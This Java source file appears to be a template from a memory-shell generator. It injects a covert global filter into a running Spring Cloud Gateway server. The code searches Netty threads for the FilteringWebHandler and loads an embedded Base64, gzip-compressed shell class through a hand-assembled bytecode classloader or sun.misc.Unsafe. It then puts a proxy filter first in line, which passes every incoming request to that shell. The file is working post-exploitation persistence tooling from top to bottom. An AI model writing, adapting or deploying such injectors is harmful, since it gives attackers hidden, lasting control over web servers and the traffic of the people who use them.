package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.lang.invoke.MethodHandles;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class ScgGlobalFilterInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public ScgGlobalFilterInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] scg global filter ready" : "[-] FilteringWebHandler not found";
        } catch (Throwable t) {
            msg = "[-] scg global filter inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private ScgGlobalFilterInjector(Object shell) {
        this.shell = shell;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        if (method == null) {
            return null;
        }
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "ScgGlobalFilterProxy[" + getClassName() + "]";
        }
        if ("getOrder".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(Integer.MIN_VALUE);
        }
        if ("filter".equals(name) && args != null && args.length == 2) {
            Object exchange = args[0];
            Object chain = args[1];
            Object[] monoHolder = new Object[1];
            if (shell != null && shell.equals(new Object[]{"scg_filter", exchange, monoHolder})
                    && monoHolder[0] != null) {
                return monoHolder[0];
            }
            try {
                Method filterMethod = chain.getClass().getMethod("filter", new Class[]{method.getParameterTypes()[0]});
                filterMethod.setAccessible(true);
                return filterMethod.invoke(chain, new Object[]{exchange});
            } catch (InvocationTargetException e) {
                throw e.getTargetException();
            }
        }
        return null;
    }

    public boolean inject() throws Exception {
        List<Object> handlers = findFilteringWebHandlers();
        if (handlers.isEmpty()) {
            return false;
        }
        boolean injected = false;
        for (int i = 0; i < handlers.size(); i++) {
            Object handler = handlers.get(i);
            ClassLoader cl = handler.getClass().getClassLoader();
            Object shellInstance = loadShell(cl);
            if (injectIntoFilteringWebHandler(handler, cl, shellInstance)) {
                injected = true;
            }
        }
        return injected;
    }

    @SuppressWarnings({"unchecked", "rawtypes"})
    private boolean injectIntoFilteringWebHandler(Object handler, ClassLoader cl, Object shellInstance) throws Exception {
        Field globalFiltersField = findField(handler.getClass(), "globalFilters");
        if (globalFiltersField == null) {
            return false;
        }
        globalFiltersField.setAccessible(true);
        Object currentObj = globalFiltersField.get(handler);
        if (!(currentObj instanceof List)) {
            return false;
        }
        List current = (List) currentObj;
        for (int i = 0; i < current.size(); i++) {
            Object item = current.get(i);
            if (item != null && Proxy.isProxyClass(item.getClass())
                    && Proxy.getInvocationHandler(item) instanceof ScgGlobalFilterInjector) {
                return true;
            }
        }
        Class<?> gwFilterIface = Class.forName("org.springframework.cloud.gateway.filter.GatewayFilter", false, cl);
        Class<?> orderedIface = Class.forName("org.springframework.core.Ordered", false, cl);
        Object proxy = Proxy.newProxyInstance(cl, new Class[]{gwFilterIface, orderedIface},
                new ScgGlobalFilterInjector(shellInstance));
        List updated = new ArrayList(current.size() + 1);
        updated.add(proxy);
        updated.addAll(current);
        setFieldValue(handler, globalFiltersField, updated);
        return true;
    }

    private List<Object> findFilteringWebHandlers() {
        List<Object> found = new ArrayList<Object>();
        Set<Object> visited = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread == null || !thread.getClass().getName().contains("NettyWebServer")) {
                continue;
            }
            Object nettyWebServer = getFieldValue(thread, "this$0");
            Object adapter = getFieldValue(nettyWebServer, "handler");
            if (adapter == null) adapter = getFieldValue(nettyWebServer, "handlerAdapter");
            Object httpHandler = getFieldValue(adapter, "httpHandler");
            scanWebHandlerTree(httpHandler, found, visited);
        }
        return found;
    }

    private void scanWebHandlerTree(Object node, List<Object> found, Set<Object> visited) {
        if (node == null || !visited.add(node)) {
            return;
        }
        if ("org.springframework.cloud.gateway.handler.FilteringWebHandler".equals(node.getClass().getName())) {
            found.add(node);
            return;
        }
        Object delegate = getFieldValue(node, "delegate");
        if (delegate != null) scanWebHandlerTree(delegate, found, visited);
        Object handler = getFieldValue(node, "handler");
        if (handler != null) scanWebHandlerTree(handler, found, visited);
        Object webHandlers = getFieldValue(node, "handlerMappings");
        if (webHandlers instanceof List) {
            List<?> list = (List<?>) webHandlers;
            for (int i = 0; i < list.size(); i++) {
                scanWebHandlerTree(list.get(i), found, visited);
            }
        }
        Object urlMap = getFieldValue(node, "urlMap");
        if (urlMap instanceof java.util.Map) {
            for (Object v : ((java.util.Map<?, ?>) urlMap).values()) {
                scanWebHandlerTree(v, found, visited);
            }
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            clazz = defineInChildLoader(cl, getClassName(), raw);
        }
        return clazz.newInstance();
    }

    private static int loaderSequence;

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = ScgGlobalFilterInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = ScgGlobalFilterInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader, new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        try {
            f.setAccessible(true);
            f.set(target, val);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(f.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(unsafe, new Object[]{f});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), val});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
